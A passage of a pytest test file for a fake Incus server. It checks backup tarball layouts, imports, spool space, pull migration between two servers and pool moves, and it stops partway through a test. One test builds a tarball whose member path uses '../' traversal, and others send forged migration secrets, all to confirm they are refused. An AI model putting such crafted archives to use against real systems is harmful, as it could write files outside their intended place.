"""The protocol fake for phase 4a (tests/_incus_fake_xhm.py, _incus_fake_tar.py and their
seams in _incus_fake.py, two_clusters in _incus_env.py, df in _incus_ssh_fake.py), one case
per rule the slices of 4a build on: the pull between two Incus servers, the pool move, the
custom volume move, backup tarballs as 7.0.2 writes them, the import and the place it spools
to, and the Proxmox VE side of a move (a node over SSH, the qm and pct REST calls).

Through the real IncusClient over the pinned TLS port. The texts and layouts are the lab's
(Incus 7.0.2, 26.12.2026), the tarball listings and index files of it are in
tests/data/incus_backup_7_0_2.

MK Dec 2026
"""
import gzip
import hashlib
import io
import json
import os
import re
import shlex
import socket
import ssl
import tarfile

import pytest

import _incus_fake_tar as tarlib
from _incus_env import two_clusters
from _incus_fake_ops import backup_tarball
from _incus_fake_tar import Block, entry, yaml_dump, yaml_load
from _incus_fake_xhm import (BACKUPS_BLOCK_MOVE, BAD_HANDSHAKE, CRIU_TEXT, POOL_LIVE_CT, POOL_LIVE_NO_TARGET,
                             POOL_LIVE_STANDALONE, POOL_MOVE_DONE, PULL_WAIT_TEXT, SAME_POOL, STATELESS_MEMBER_MOVE,
                             TLS_UNKNOWN, VOLUME_EXISTS, VOLUME_IN_USE, VOLUME_NOT_IN_POOL, PveCluster,
                             shell_problem)
from _incus_ssh_fake import IncusSshFake, make_ssh_key
from pegaprox.core.incus_client import IncusClient, IncusError, api_path, instance_path, operation_path
from pegaprox.core.incus_identity import generate_identity

DATA = os.path.join(os.path.dirname(__file__), 'data', 'incus_backup_7_0_2')
MIB = 1 << 20


@pytest.fixture(scope='module')
def ident():
    return generate_identity('pegaprox')


def _client(fake, ident, port=None):
    return IncusClient(fake.host, port or fake.port, ident.cert_pem, ident.key_pem, fake.cert_pem)


@pytest.fixture
def two(tmp_path, ident):
    """The lab cluster (.a, incus-1..3) and the standalone incus-4 (.b), peers, with a client each."""
    with two_clusters(tmp_path) as t:
        t.a.trust(ident.cert_pem)
        t.b.trust(ident.cert_pem)
        t.ca, t.cb = _client(t.a, ident), _client(t.b, ident)
        try:
            yield t
        finally:
            t.ca.close()
            t.cb.close()


def _err(fn):
    with pytest.raises(IncusError) as e:
        fn()
    return e.value.status, e.value.message


def _done(c, r, timeout=10):
    return c.wait(r, timeout=timeout, check=False)


def _stop(fake, name, project='default'):
    inst = fake.instance(name, project)
    inst['status'], inst['status_code'] = 'Stopped', 102
    inst['config']['volatile.last_state.power'] = 'STOPPED'
    return inst


def _lst(path):
    return {row[3]: row for row in tarlib.listing(path)}


def _export(c, name, backup, path):
    s = c.stream(api_path('instances', name, 'backups', backup, 'export'))
    with open(path, 'wb') as f:
        for piece in s:
            f.write(piece)
    return s.length, os.path.getsize(path)


def _backup(c, guest, **body):
    r = c.post(api_path('instances', guest, 'backups'), dict({'name': 'b0', 'instance_only': True}, **body))
    return _done(c, r)


def _ws_get(fake, path):
    """A websocket GET without a client certificate, as a target dials: the whole answer."""
    raw = socket.create_connection((fake.host, fake.port), timeout=5)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname, ctx.verify_mode = False, ssl.CERT_NONE
    with ctx.wrap_socket(raw) as s:
        s.sendall((f'GET {path} HTTP/1.1\r\nHost: x\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n'
                   'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\n\r\n').encode())
        got = b''
        while b'\r\n\r\n' not in got:
            got += _recv(s, len(got))
        head, _, body = got.partition(b'\r\n\r\n')
        m = re.search(rb'Content-Length: (\d+)', head)
        while m and len(body) < int(m.group(1)):
            body += _recv(s, len(body))
    return head.decode().split('\r\n')[0], body


def _recv(s, had, most=1 << 20):
    """A piece of what the fake sends: it closing early or sending past `most` fails the test."""
    piece = s.recv(4096)
    assert piece and had + len(piece) <= most, f'the fake closed after {had} bytes, or sent more than {most}'
    return piece


def _upload(c, blob, **headers):
    hdrs = {f'X-Incus-{k}': v for k, v in headers.items()}
    return c.upload(api_path('instances'), io.BytesIO(blob), length=len(blob), headers=hdrs)


def _tar(members, gz=False):
    """A tarball of (name, kind, data) members, as a sender crafts one."""
    raw = io.BytesIO()
    with tarfile.open(fileobj=raw, mode='w', format=tarfile.PAX_FORMAT) as tar:
        for name, kind, data in members:
            ti = tarfile.TarInfo(name)
            ti.type = tarfile.DIRTYPE if kind == 'dir' else tarfile.REGTYPE
            ti.size = len(data) if kind != 'dir' else 0
            ti.mode = 0o755 if kind == 'dir' else 0o644
            tar.addfile(ti, io.BytesIO(data) if kind != 'dir' else None)
    blob = raw.getvalue()
    return gzip.compress(blob) if gz else blob


def _index(name, itype='container', volume=True, uuid_=None):
    cfg = {'limits.memory': '256MiB'}
    if uuid_:
        cfg['volatile.uuid'] = uuid_
    devs = {'root': {'path': '/', 'pool': 'local', 'type': 'disk'}}
    doc = {'name': name, 'backend': 'dir', 'pool': 'local', 'optimized': False, 'optimized_header': False,
           'type': itype, 'config': {'container': {'architecture': 'x86_64', 'config': cfg, 'devices': devs,
                                                   'ephemeral': False, 'profiles': [], 'stateful': False,
                                                   'description': '', 'name': name, 'type': itype}}}
    if volume:
        doc['config']['volume'] = {'config': {}, 'description': '', 'name': name, 'type': itype, 'used_by': [],
                                   'content_type': 'block' if itype == 'virtual-machine' else 'filesystem',
                                   'project': 'default'}
    return yaml_dump(doc).encode()


# ---------------------------------------------------------------------------
# the tarball, as the lab showed it
# ---------------------------------------------------------------------------

def test_the_yaml_reader_reads_the_lab_index_files_and_its_writer_reads_back():
    """No PyYAML in CI: the fake's own reader takes the lab's index files (go-yaml's block
    layout, PyYAML's anchors in the refused one) and what its writer writes."""
    vm = yaml_load(open(os.path.join(DATA, 'vm-index.yaml')).read())
    ct = yaml_load(open(os.path.join(DATA, 'ct-index.yaml')).read())
    assert (vm['type'], vm['config']['volume']['content_type']) == ('virtual-machine', 'block')
    assert (ct['type'], ct['config']['volume']['content_type']) == ('container', 'filesystem')
    assert vm['optimized'] is False and ct['config']['container']['config']['image.serial'] == '20261218_05:24'
    assert ct['config']['container']['config']['volatile.idmap.current'].startswith('[{"Isuid":true')
    refused = yaml_load(open(os.path.join(DATA, 'crafted-ct-index-no-volume.yaml')).read())
    assert refused['config']['container']['expanded_devices'] == refused['config']['container']['devices']
    assert 'volume' not in refused['config']
    for doc in (vm, ct, refused):
        assert yaml_load(yaml_dump(doc)) == doc
    assert yaml_load('{"name": "x", "config": {"container": {}}}') == {'name': 'x', 'config': {'container': {}}}


def test_a_vm_backup_has_the_lab_layout_and_its_exact_length(two, tmp_path):
    """backup/index.yaml first, backup/virtual-machine (65534/0 d--x------), the disk last as
    backup/virtual-machine.img (0/0 0600) at its full size; the export says its length."""
    a, c = two.a, two.ca
    disk = a.set_disk('vm1', size=3 * MIB + 512)
    assert _backup(c, 'vm1', compression_algorithm='none')['status'] == 'Success'
    length, got = _export(c, 'vm1', 'b0', str(tmp_path / 'vm1.tar'))
    assert length == got
    rows = tarlib.listing(str(tmp_path / 'vm1.tar'))
    assert rows[0][3] == 'backup/index.yaml' and rows[-1][3] == 'backup/virtual-machine.img'
    lab = {ln.split()[-1]: ln.split() for ln in open(os.path.join(DATA, 'vm-list.txt')).read().splitlines()}
    mine = _lst(str(tmp_path / 'vm1.tar'))
    for name in ('backup/index.yaml', 'backup/virtual-machine', 'backup/virtual-machine/OVMF_VARS_4M.fd',
                 'backup/virtual-machine/backup.yaml', 'backup/virtual-machine.img'):
        assert (mine[name][0], mine[name][1]) == (lab[name][0], lab[name][1]), name
    assert mine['backup/virtual-machine.img'][2] == disk.size
    with tarfile.open(str(tmp_path / 'vm1.tar')) as tar:
        img = tar.extractfile('backup/virtual-machine.img').read()
        index = yaml_load(tar.extractfile('backup/index.yaml').read())
    assert hashlib.sha256(img).hexdigest() == disk.sha256()
    assert index['config']['volume']['content_type'] == 'block' and index['config']['container']['name'] == 'vm1'


def test_a_ct_backup_holds_the_guests_own_ids_and_the_host_ids_outside_rootfs(two, tmp_path):
    """backup/container 1000000/0, credentials 1000000/1000000, the rootfs 0-based as the
    7.0.2 writer unshifts it (0/42, 998/998); a hard link names the full archive path."""
    a, c = two.a, two.ca
    _stop(a, 'web1')
    assert _backup(c, 'web1', compression_algorithm='none')['status'] == 'Success'
    _export(c, 'web1', 'b0', str(tmp_path / 'web1.tar'))
    mine = _lst(str(tmp_path / 'web1.tar'))
    lab = {ln.split()[-1] if ' link to ' not in ln else ln.split()[5]: ln.split()
           for ln in open(os.path.join(DATA, 'ct-list.txt')).read().splitlines()}
    for name in ('backup/container', 'backup/container/credentials', 'backup/container/backup.yaml',
                 'backup/container/rootfs'):
        assert (mine[name][0], mine[name][1]) == (lab[name][0], lab[name][1]), name
    assert mine['backup/container/rootfs/etc/shadow'][1] == '0/42'
    assert mine['backup/container/rootfs/var/lib/systemd/network'][1] == '998/998'
    with tarfile.open(str(tmp_path / 'web1.tar')) as tar:
        hard = tar.getmember('backup/container/rootfs/usr/bin/perl5.40.1')
    assert hard.islnk() and hard.linkname == 'backup/container/rootfs/usr/bin/perl'
    assert 'backup/container/rootfs/usr/bin/perl' in ' '.join(next(v for k, v in lab.items() if 'perl5' in k))


def test_backups_are_gzip_unless_asked_and_an_unknown_algorithm_is_refused(two, tmp_path):
    a, c = two.a, two.ca
    _stop(a, 'web1')
    assert _backup(c, 'web1')['status'] == 'Success'
    _export(c, 'web1', 'b0', str(tmp_path / 'gz'))
    assert open(str(tmp_path / 'gz'), 'rb').read(2) == b'\x1f\x8b'
    assert _err(lambda: c.post(api_path('instances', 'web1', 'backups'), {'name': 'b1', 'compression_algorithm':
                                                                          'bogus'})) == \
        (400, 'Compression algorithm "bogus" isn\'t currently supported')
    c.request('PATCH', '/1.0', body={'config': {'backups.compression_algorithm': 'none'}})
    assert _backup(c, 'web1', name='b2')['status'] == 'Success'
    _export(c, 'web1', 'b2', str(tmp_path / 'plain'))
    assert tarlib.sniff(open(str(tmp_path / 'plain'), 'rb').read(512)) == 'tar'


def test_the_progress_of_a_backup_is_bytes_written_not_a_percentage(two):
    a, c = two.a, two.ca
    _stop(a, 'web1')
    op = _backup(c, 'web1', compression_algorithm='gzip')
    said = op['metadata']['create_backup_progress']
    assert re.fullmatch(r'\d+(\.\d+)?(B|kB|MB|GB) \(\d+(\.\d+)?(B|kB|MB|GB)/s\)', said), said
    assert '%' not in json.dumps(op['metadata'])


# ---------------------------------------------------------------------------
# the import of a tarball
# ---------------------------------------------------------------------------

@pytest.mark.parametrize('members, want', [
    ([('backup/container', 'dir', b'')], (400, 'Backup is missing at "backup/index.yaml"')),
    ([('backup/index.yaml', 'file', b'name: x\nbackend: dir\n')], (400, 'Backup file is missing required information')),
])
def test_a_tarball_without_index_or_config_is_refused_once_the_whole_body_is_in(two, members, want):
    a, c = two.a, two.ca
    blob = _tar(members + [('backup/container/rootfs/pad', 'file', b'\0' * (2 * MIB))])
    assert _err(lambda: _upload(c, blob, name='imp1')) == want
    assert a.spools[-1]['bytes'] == len(blob) and a.backup_uploads[-1]['complete']
    assert ('default', 'imp1') not in a.instances


def test_an_index_without_the_volume_struct_fails_the_operation_after_the_202(two):
    a, c = two.a, two.ca
    blob = _tar([('backup/index.yaml', 'file', _index('imp1', volume=False)), ('backup/container', 'dir', b''),
                 ('backup/container/rootfs', 'dir', b'')])
    op = _done(c, _upload(c, blob, name='imp1'))
    assert (op['status'], op['err']) == ('Failure', tarlib.NO_VOLUME_STRUCT)
    assert ('default', 'imp1') not in a.instances


def test_a_vm_tarball_without_its_directory_entry_fails_with_the_tar_text(two):
    c = two.ca
    blob = _tar([('backup/index.yaml', 'file', _index('l0-vmimp', 'virtual-machine')),
                 ('backup/virtual-machine.img', 'file', b'\0' * MIB)])
    op = _done(c, _upload(c, blob))
    assert op['status'] == 'Failure'
    assert op['err'] == ('Create instance from backup: Error starting unpack: Failed to run: tar -xf - '
                         '--xattrs-include=* --restrict --force-local --numeric-owner -C '
                         '/var/lib/incus/storage-pools/local/virtual-machines/l0-vmimp --strip-components=2 '
                         'backup/virtual-machine: exit status 2 (tar: backup/virtual-machine: Not found in archive\n'
                         'tar: Exiting with failure status due to previous errors)')


def test_a_member_with_dotdot_fails_with_the_tar_text_and_nothing_lands(two):
    a, c = two.a, two.ca
    blob = _tar([('backup/index.yaml', 'file', _index('l0-dotdot')), ('backup/container', 'dir', b''),
                 ('backup/container/rootfs/../../../../tmp/l0-dotdot', 'file', b'x')])
    op = _done(c, _upload(c, blob))
    assert op['err'] == ("Create instance from backup: Error starting unpack: Failed to run: tar -xf - "
                         "--xattrs-include=* --restrict --force-local --numeric-owner -C "
                         "/var/lib/incus/storage-pools/local/containers/l0-dotdot --strip-components=2 "
                         "backup/container: exit status 2 (tar: Removing leading "
                         "`backup/container/rootfs/../../../../' from member names\n"
                         "tar: backup/container/rootfs/../../../../tmp/l0-dotdot: Member name contains '..'\n"
                         "tar: Exiting with failure status due to previous errors)")
    assert ('default', 'l0-dotdot') not in a.instances


@pytest.mark.parametrize('gz', [False, True])
def test_the_minimal_tarballs_of_the_lab_import_with_a_new_uuid(two, gz):
    """VM: index, backup/virtual-machine/, the .img; CT: index, backup/container/, rootfs.
    No uuid in the index: a new one. profiles [] stays []. The content lands as sent."""
    a, c = two.a, two.ca
    disk = b'\x01' * MIB + b'\x02' * 4096
    vm = _tar([('backup/index.yaml', 'file', _index('vm2', 'virtual-machine')),
               ('backup/virtual-machine', 'dir', b''), ('backup/virtual-machine.img', 'file', disk)], gz)
    ct = _tar([('backup/index.yaml', 'file', _index('ct2')), ('backup/container', 'dir', b''),
               ('backup/container/rootfs', 'dir', b''), ('backup/container/rootfs/etc', 'dir', b''),
               ('backup/container/rootfs/etc/hostname', 'file', b'ct2\n')], gz)
    for blob, name in ((vm, 'vm2'), (ct, 'ct2')):
        assert _done(c, _upload(c, blob))['status'] == 'Success', name
        inst = a.instance(name)
        assert inst['profiles'] == [] and inst['config']['volatile.uuid']
    assert a.instance('vm2')['_content'].sha256() == hashlib.sha256(disk).hexdigest()
    assert [e['name'] for e in a.instance('ct2')['_content']] == ['etc', 'etc/hostname']
    assert a.instance('vm2')['config']['volatile.uuid'] != a.instance('ct2')['config']['volatile.uuid']


def test_a_uuid_in_the_index_is_kept_even_when_another_guest_has_it(two):
    a, c = two.a, two.ca
    uid = a.instance('web1')['config']['volatile.uuid']
    blob = _tar([('backup/index.yaml', 'file', _index('l0-cttwin', uuid_=uid)), ('backup/container', 'dir', b''),
                 ('backup/container/rootfs', 'dir', b'')])
    assert _done(c, _upload(c, blob))['status'] == 'Success'
    assert a.instance('l0-cttwin')['config']['volatile.uuid'] == uid == a.instance('web1')['config']['volatile.uuid']


def test_an_import_ignores_target_and_lands_on_the_member_that_got_it(two, ident):
    a = two.a
    port = a.listen_as('incus-3')
    blob = _tar([('backup/index.yaml', 'file', _index('ct3')), ('backup/container', 'dir', b''),
                 ('backup/container/rootfs', 'dir', b'')])
    with _client(a, ident, port) as c3:
        r = c3.upload(api_path('instances'), io.BytesIO(blob), length=len(blob), target='incus-2')
        assert _done(c3, r)['status'] == 'Success'
    assert a.instance('ct3')['location'] == 'incus-3'


def test_a_full_spool_place_refuses_and_the_backups_volume_is_that_place(two):
    """createFromBackup writes the whole body to /var/lib/incus/backups first: the root file
    system of the member, or the pool of storage.backups_volume."""
    a, c = two.a, two.ca
    blob = _tar([('backup/index.yaml', 'file', _index('big')), ('backup/container', 'dir', b''),
                 ('backup/container/rootfs/pad', 'file', b'\0' * (2 * MIB))])
    a.set_spool('incus-1', free=MIB)
    status, text = _err(lambda: _upload(c, blob))
    assert status == 500 and re.fullmatch(r'write /var/lib/incus/backups/incus_backup_\d+: no space left on device',
                                          text), text
    assert a.spools[-1]['place'] == '/' and ('default', 'big') not in a.instances
    a.set_spool('incus-1', free=8 * MIB, total=10 * MIB, backups_volume='local/backups')
    assert a.spool_place('incus-1')[0] == '/var/lib/incus/storage-pools/local'
    assert c.get(api_path('storage-pools', 'local', 'resources'), target='incus-1')['space'] == \
        {'used': 2 * MIB, 'total': 10 * MIB}                            # what REST says of that pool
    assert c.get('/1.0', target='incus-1')['config']['storage.backups_volume'] == 'local/backups'
    assert a.server_config.get('storage.backups_volume') is None        # a member key, not the cluster's
    assert _done(c, _upload(c, blob))['status'] == 'Success'
    assert a.spools[-1]['place'] == '/var/lib/incus/storage-pools/local'


def test_the_spool_counts_in_df_until_the_restore_ends(two):
    a, c = two.a, two.ca
    a.set_spool('incus-1', free=50 * MIB)
    blob = _tar([('backup/index.yaml', 'file', _index('held')), ('backup/container', 'dir', b''),
                 ('backup/container/rootfs/pad', 'file', b'\0' * (3 * MIB))])
    a.plan_operation(hold=True)
    r = _upload(c, blob)
    assert a.spool_df('incus-1')[3] == 50 * MIB - len(blob)
    a.finish_operation(r.metadata['id'])
    assert _done(c, r)['status'] == 'Success'
    assert a.spool_df('incus-1')[3] == 50 * MIB


def test_an_import_over_the_project_disk_budget_is_refused_while_it_spools(two):
    """GetSpaceBudget: limits.disk less what the project counts; the QuotaWriter stops the spool."""
    a, c = two.a, two.ca
    for inst in list(a.instances.values()):
        if inst['project'] == 'tenant-b':
            a.delete_instance(inst['name'], 'tenant-b')
    a.projects['tenant-b']['config']['limits.disk'] = '1MiB'
    blob = _tar([('backup/index.yaml', 'file', _index('over')), ('backup/container', 'dir', b''),
                 ('backup/container/rootfs/pad', 'file', b'\0' * (2 * MIB))])
    status, text = _err(lambda: c.upload(api_path('instances'), io.BytesIO(blob), length=len(blob), project='tenant-b'))
    assert status == 500 and re.fullmatch(r'reached \d+ bytes, exceeding quota of 1048576', text), text
    assert a.spools[-1]['bytes'] < len(blob)


def test_a_tarball_of_the_phase3a_fake_still_takes_its_path(two):
    a, c = two.a, two.ca
    assert _done(c, _upload(c, backup_tarball('old1')))['status'] == 'Success'
    assert ('default', 'old1') in a.instances and a.spools[-1]['path'] is None


def test_df_over_ssh_reads_the_spool_knob(two):
    a = two.a
    a.set_spool('incus-2', free=7 * MIB, total=40 * MIB)
    key = make_ssh_key()
    with IncusSshFake(incus=a, authorized=[key.public]) as ssh:
        with ssh.client('incus-2', key=key) as cli:
            _, out, _ = cli.exec_command('df -B1 --output=avail /var/lib/incus/backups')
            assert out.read().decode().split() == ['Avail', str(7 * MIB)]
            _, out, _ = cli.exec_command('df -B1 /var/lib/incus/backups')
            assert out.read().decode().splitlines()[1].split()[:4] == ['/dev/sda1', str(40 * MIB), str(33 * MIB),
                                                                       str(7 * MIB)]
            # with storage.backups_volume the backups directory is on that pool, / stays the root fs
            a.set_spool('incus-2', free=3 * MIB, total=9 * MIB, backups_volume='local/backups')
            _, out, _ = cli.exec_command('df -P -B1 /var/lib/incus/backups')
            row = out.read().decode().splitlines()[1].split()
            assert (row[0], row[3], row[5]) == ('/dev/sdb1', str(3 * MIB), '/var/lib/incus/storage-pools/local')
            _, out, _ = cli.exec_command('df -P -B1 /')
            assert out.read().decode().splitlines()[1].split()[0] == '/dev/sda1'


# ---------------------------------------------------------------------------
# the pull: the source half, the target half, two fakes as peers
# ---------------------------------------------------------------------------

def _source(c, name, **body):
    return c.post(instance_path(name), dict({'migration': True, 'live': False, 'instance_only': True}, **body))


def _sink(r, src_fake, guest, itype='container', **over):
    md = r.metadata
    src = {'type': 'migration', 'mode': 'pull', 'operation': f'https://{src_fake.host}:{src_fake.port}'
                                                             f'/1.0/operations/{md["id"]}',
           'certificate': src_fake.cert_pem, 'secrets': {k: md['metadata'][k] for k in ('control', 'fs')},
           'instance_only': True}
    src.update(over.pop('source', {}))
    body = dict({'name': guest, 'type': itype, 'architecture': 'x86_64', 'profiles': ['default'],
                 'devices': {'root': {'type': 'disk', 'path': '/', 'pool': 'local'}}, 'source': src}, **over)
    return body


def test_the_source_half_gives_its_secrets_in_the_post_answer_only_and_backups_do_not_refuse(two):
    a, c = two.a, two.ca
    _stop(a, 'web1')
    a.add_backup('web1')
    r = _source(c, 'web1')
    md = r.metadata
    assert (md['class'], md['description'], md['may_cancel'], md['location']) == \
        ('websocket', 'Migrating instance', True, 'incus-1')
    assert sorted(md['metadata']) == ['control', 'fs'] and all(re.fullmatch(r'[0-9a-f]{64}', v)
                                                              for v in md['metadata'].values())
    assert c.operation(r)['metadata'] == {}
    assert not any(v in json.dumps(list(a.event_log)) for v in md['metadata'].values())


def test_an_unconnected_source_half_fails_after_the_wait_with_the_lab_text(two):
    a, c = two.a, two.ca
    now = [1000.0]
    a.clock = lambda: now[0]
    _stop(a, 'web1')
    r = _source(c, 'web1')
    now[0] += 29.9
    assert c.operation(r)['status'] == 'Running'
    now[0] += 0.2
    op = c.operation(r)
    assert (op['status'], op['status_code'], op['err']) == ('Failure', 400, PULL_WAIT_TEXT)


def test_a_cancelled_source_half_is_cancelled_and_the_guest_stays(two):
    a, c = two.a, two.ca
    _stop(a, 'web1')
    r = _source(c, 'web1')
    c.cancel(r)
    op = c.operation(r)
    assert (op['status'], op['status_code'], op['may_cancel']) == ('Cancelled', 401, False)
    assert a.instance('web1')['status'] == 'Stopped'


def test_a_running_container_with_live_and_no_criu_is_500(two):
    c = two.ca
    assert _err(lambda: _source(c, 'web1', live=True)) == (500, CRIU_TEXT)
    assert _source(c, 'web1').metadata['status'] == 'Running'           # live false is taken


@pytest.mark.parametrize('itype, name', [('container', 'web1'), ('virtual-machine', 'vm1')])
def test_a_pull_between_two_fakes_moves_the_content_and_leaves_the_source(two, itype, name):
    a, b, ca, cb = two.a, two.b, two.ca, two.cb
    _stop(a, name)
    if itype == 'virtual-machine':
        a.set_disk(name, size=2 * MIB + 7)
    a.add_snapshot(name, 'snap0')
    r = _source(ca, name, instance_only=False)
    t = cb.post(api_path('instances'), _sink(r, a, name, itype, source={'instance_only': False}))
    assert t.metadata['description'] == 'Creating instance'
    assert _done(cb, t)['status'] == 'Success'
    assert _done(ca, r)['status'] == 'Success'
    src, dst = a.instance(name), b.instance(name)
    got = dst['_content'].sha256() if itype == 'virtual-machine' else tarlib.tree_digest(dst['_content'])
    want = a.content_of(src).sha256() if itype == 'virtual-machine' else tarlib.tree_digest(a.content_of(src))
    assert got == want
    assert list(dst['_snapshots']) == ['snap0'] and dst['status'] == 'Stopped' and dst['location'] == 'none'
    assert dst['config']['volatile.uuid'] != src['config']['volatile.uuid']
    assert ('default', name) in a.instances


def test_the_target_pins_the_certificate_it_was_given(two):
    a, b, ca, cb = two.a, two.b, two.ca, two.cb
    _stop(a, 'web1')
    r = _source(ca, 'web1')
    t = cb.post(api_path('instances'), _sink(r, a, 'web1', source={'certificate': b.cert_pem}))
    op = _done(cb, t)
    assert (op['status'], op['err']) == ('Failure', 'Error transferring instance data: Failed waiting for '
                                                    f'migration control connection on target: {TLS_UNKNOWN}')
    assert ('default', 'web1') not in b.instances


def test_a_wrong_secret_fails_the_target_and_the_source_answers_403(two):
    a, ca, cb = two.a, two.ca, two.cb
    _stop(a, 'web1')
    r = _source(ca, 'web1')
    t = cb.post(api_path('instances'), _sink(r, a, 'web1', source={'secrets': {'control': 'ab' * 32,
                                                                                      'fs': 'cd' * 32}}))
    op = _done(cb, t)
    assert op['err'].endswith(f'on target: {BAD_HANDSHAKE}'), op['err']
    line, body = _ws_get(a, f'{operation_path(r.metadata["id"])}/websocket?secret={"ab" * 32}')
    assert line.startswith('HTTP/1.1 403') and json.loads(body)['error'] == 'Invalid migration source secret'
    line, body = _ws_get(a, f'{operation_path(r.metadata["id"])}/websocket')
    assert json.loads(body)['error'] == 'Missing migration source secret'


def test_the_source_websocket_needs_no_certificate_but_a_console_one_still_does(two, ident):
    """The secret is the key of a migration socket (AllowUntrusted); every other operation
    socket keeps the trust check."""
    a, c = two.a, two.ca
    r = c.post(instance_path('web1', 'exec'), {'command': ['sh'], 'interactive': True, 'wait-for-websocket': True})
    secret = r.metadata['metadata']['fds']['0']
    line, body = _ws_get(a, f'{operation_path(r.metadata["id"])}/websocket?secret={secret}')
    assert line.startswith('HTTP/1.1 403') and json.loads(body)['error'] == 'not authorized'
    _stop(a, 'vm1')
    src = _source(c, 'vm1')
    line, _ = _ws_get(a, f'{operation_path(src.metadata["id"])}/websocket?secret={src.metadata["metadata"]["fs"]}')
    assert line.startswith('HTTP/1.1 101')


def test_a_blocked_address_fails_the_target_and_leaves_the_source(two):
    a, b, ca, cb = two.a, two.b, two.ca, two.cb
    _stop(a, 'web1')
    r = _source(ca, 'web1')
    body = _sink(r, a, 'web1', source={'operation': f'https://192.168.1.61:8443/1.0/operations/{r.metadata["id"]}'})
    two.peers.block('192.168.1.61:8443')
    op = _done(cb, cb.post(api_path('instances'), body))
    assert op['err'] == ('Error transferring instance data: Failed waiting for migration control connection on '
                         'target: dial tcp 192.168.1.61:8443: connect: connection refused')
    assert ('default', 'web1') in a.instances and ('default', 'web1') not in b.instances
    two.peers.unblock('192.168.1.61:8443')
    r2 = _source(ca, 'web1')
    body = _sink(r2, a, 'web1', source={'operation': f'https://192.168.1.61:8443/1.0/operations/{r2.metadata["id"]}'})
    assert _done(cb, cb.post(api_path('instances'), body))['status'] == 'Success'


def test_a_target_after_the_window_fails(two):
    a, ca, cb = two.a, two.ca, two.cb
    now = [50.0]
    a.clock = lambda: now[0]
    _stop(a, 'web1')
    r = _source(ca, 'web1')
    now[0] += 31
    assert ca.operation(r)['status'] == 'Failure'
    op = _done(cb, cb.post(api_path('instances'), _sink(r, a, 'web1')))
    assert op['err'].endswith(f'on target: {BAD_HANDSHAKE}'), op['err']


def test_a_cut_stream_fails_the_target_and_takes_its_record_back(two):
    a, b, ca, cb = two.a, two.b, two.ca, two.cb
    _stop(a, 'vm1')
    a.set_disk('vm1', size=4 * MIB)
    a.cut_next_pull(MIB)
    r = _source(ca, 'vm1')
    op = _done(cb, cb.post(api_path('instances'), _sink(r, a, 'vm1', 'virtual-machine')))
    assert op['status'] == 'Failure' and op['err'].startswith('Error transferring instance data: Failed migration '
                                                              'on target: ')
    assert ('default', 'vm1') not in b.instances


@pytest.mark.parametrize('over, want', [
    ({'source': {'mode': 'relay'}}, (501, 'Mode "relay" not implemented')),
    ({'architecture': ''}, (400, "Architecture isn't supported:")),
    ({'source': {'secrets': {'fs': 'x'}}}, (500, 'Expected "control" connection secret missing from migration sink '
                                                 'target request')),
    ({'source': {'certificate': 'no pem'}}, (500, 'Failed setting up websocket dialer for migration sink connections: '
                                                  'Failed PEM decoding certificate')),
    ({'name': 'taken'}, (500, 'Failed creating instance record: Instance "taken" already exists')),
])
def test_what_the_target_half_refuses(two, over, want):
    a, b, ca, cb = two.a, two.b, two.ca, two.cb
    b.add_instance('taken', status='Stopped')
    _stop(a, 'web1')
    r = _source(ca, 'web1')
    assert _err(lambda: cb.post(api_path('instances'), _sink(r, a, 'web1', **over))) == want
    assert set(b.instances) == {('default', 'taken')}


def test_a_root_pool_the_target_lacks_is_quietly_replaced(two):
    """instanceFindStoragePool: a pool that is not there gives way to the profile's root pool."""
    a, b, ca, cb = two.a, two.b, two.ca, two.cb
    _stop(a, 'web1')
    r = _source(ca, 'web1')
    body = _sink(r, a, 'web1', devices={'root': {'type': 'disk', 'path': '/', 'pool': 'fast'}})
    assert _done(cb, cb.post(api_path('instances'), body))['status'] == 'Success'
    assert b.instance('web1')['devices']['root']['pool'] == 'local'
    assert (b.pulls[-1]['pool_asked'], b.pulls[-1]['pool_replaced']) == ('fast', True)


def test_two_clusters_are_peers_at_the_lab_addresses(two):
    assert set(two.peers.addresses) >= {'192.168.1.61:8443', '192.168.1.62:8443', '192.168.1.63:8443',
                                        '192.168.1.64:8443'}
    assert two.peers.addresses['192.168.1.64:8443'] is two.b and two.a.peers is two.peers
    assert (two.a.clustered, two.b.clustered, two.b.version) == (True, False, '7.0.2')
    assert two.a.real_backups and two.b.real_backups
    assert (two.b.pools['local']['driver'], set(two.b.instances)) == ('dir', set())


# ---------------------------------------------------------------------------
# the pool move and the custom volume move
# ---------------------------------------------------------------------------

def _pool(fake, name='l0pool'):
    fake.add_pool(name, driver='dir', config={'source': f'/var/lib/incus/storage-pools/{name}'})


@pytest.mark.parametrize('where, name, target, want', [
    ('a', 'web1', None, POOL_LIVE_CT),
    ('a', 'vm1', None, POOL_LIVE_NO_TARGET),
    ('a', 'vm1', 'incus-1', STATELESS_MEMBER_MOVE),
    ('b', 'vm9', None, POOL_LIVE_STANDALONE),
])
def test_a_running_guest_s_pool_move_is_refused_with_the_lab_texts(two, where, name, target, want):
    fake, c = (two.a, two.ca) if where == 'a' else (two.b, two.cb)
    if where == 'b':
        fake.add_instance('vm9', itype='virtual-machine')
    _pool(fake)
    assert fake.instance(name)['status'] == 'Running'
    assert _err(lambda: c.post(instance_path(name), {'migration': True, 'pool': 'l0pool'}, target=target)) == \
        (400, want)
    assert fake.instance(name)['devices'].get('root', {}).get('pool') != 'l0pool' and fake.pool_moves == []


def test_a_stopped_pool_move_drops_the_backups_and_keeps_the_rest(two):
    a, c = two.a, two.ca
    _pool(a)
    inst = _stop(a, 'web1')
    a.add_backup('web1')
    a.add_snapshot('web1', 'snap0')
    uid = inst['config']['volatile.uuid']
    op = _done(c, c.post(instance_path('web1'), {'pool': 'l0pool'}))
    assert (op['status'], op['description'], op['metadata']) == ('Success', 'Migrating instance', POOL_MOVE_DONE)
    assert inst['devices']['root'] == {'path': '/', 'pool': 'l0pool', 'type': 'disk'}
    assert c.get(api_path('instances', 'web1', 'backups')) == []
    assert (inst['config']['volatile.uuid'], list(inst['_snapshots']), inst['status']) == (uid, ['snap0'], 'Stopped')
    assert a.pool_moves[-1]['backups_dropped'] == ['backup0']


def test_a_pool_move_that_ends_at_once_ends_well(two):
    """With no duration the operation ends inside the POST, before the fake held it as `op`."""
    a, c = two.a, two.ca
    _pool(a)
